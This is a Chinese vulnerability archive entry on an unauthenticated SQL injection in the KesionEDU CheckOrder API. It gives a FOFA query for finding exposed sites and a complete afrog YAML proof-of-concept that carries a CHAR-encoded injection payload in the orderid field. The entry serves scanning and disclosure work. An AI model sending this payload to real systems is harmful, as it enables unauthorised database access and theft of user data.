---
title: 'kesion-edu-check-order-sqli: 科汛新职教网校系统KesionEDU CheckOrder SQL注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: KesionEDU
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kesion-edu-check-order-sqli.yaml
biupoc_url: https://poc.biu.life/ti/0UqNu5P2PIcuUnHWt_xQ9k35pX0hIwtxUOuotS0FlNnLgD9kMmi2MHWoehW0X5P0L1aHKKV39-9HowXImXPDQkbrVToIA8Y3t3pMgymjXOCABKBkRvZSYmP0Fgdj3H0ErurhSwG8nE-NFA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%B1%9B/%E7%A7%91%E6%B1%9B%E6%96%B0%E8%81%8C%E6%95%99%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9FCheckOrder%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/user_hs/article/details/144820920
- https://avd.aliyun.com/detail?id=AVD-2021-699481
- https://ddpoc.com/DVB-2024-8026.html
- https://cn-sec.com/archives/3568009.html
- https://cn-sec.com/archives/3561887.html
- https://www.kesion.com/product_log/
---

# kesion-edu-check-order-sqli: 科汛新职教网校系统KesionEDU CheckOrder SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0UqNu5P2PIcuUnHWt_xQ9k35pX0hIwtxUOuotS0FlNnLgD9kMmi2MHWoehW0X5P0L1aHKKV39-9HowXImXPDQkbrVToIA8Y3t3pMgymjXOCABKBkRvZSYmP0Fgdj3H0ErurhSwG8nE-NFA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：KesionEDU
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

科汛新职教网校系统KesionEDU CheckOrder 接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL 注入漏洞获取数据库中的信息（例如管理员后台密码、站点用户个人信息）之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。fofa: body="/KS_Inc/static/edu"

## PoC

```yaml
id: kesion-edu-check-order-sqli

info:
  name: 科汛新职教网校系统KesionEDU CheckOrder SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    科汛新职教网校系统KesionEDU CheckOrder 接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL 注入漏洞获取数据库中的信息（例如管理员后台密码、站点用户个人信息）之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。
    fofa: body="/KS_Inc/static/edu"
  reference:
    - https://mp.weixin.qq.com/s/DKCdBFEs1bVO7k7PS3Bjeg
  tags: kesion,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /webapi/APP/CheckOrder
      body: |
        {
          "orderid": "1' AND 7755 IN (SELECT (CHAR(113)+CHAR(107)+CHAR(112)+CHAR(122)+CHAR(113)+(SELECT (CASE WHEN (7755=7755) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(113)+CHAR(107)+CHAR(107)+CHAR(113)))-- Ahbw",
          "apptoken": "1",
          "ordertype": "1",
        }
    expression: response.status == 500 && response.body.bcontains(b"qkpzq1qqkkq")
expression: r0()
```

独立文件：[`pocs/2025/2025_kesion-edu-check-order-sqli-科汛新职教网校系统kesionedu-checkorder-sql注入.yaml`](../../pocs/2025/2025_kesion-edu-check-order-sqli-科汛新职教网校系统kesionedu-checkorder-sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kesion-edu-check-order-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A7%91%E6%B1%9B/%E7%A7%91%E6%B1%9B%E6%96%B0%E8%81%8C%E6%95%99%E7%BD%91%E6%A0%A1%E7%B3%BB%E7%BB%9FCheckOrder%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/user_hs/article/details/144820920
- https://avd.aliyun.com/detail?id=AVD-2021-699481
- https://ddpoc.com/DVB-2024-8026.html
- https://cn-sec.com/archives/3568009.html
- https://cn-sec.com/archives/3561887.html
- https://www.kesion.com/product_log/
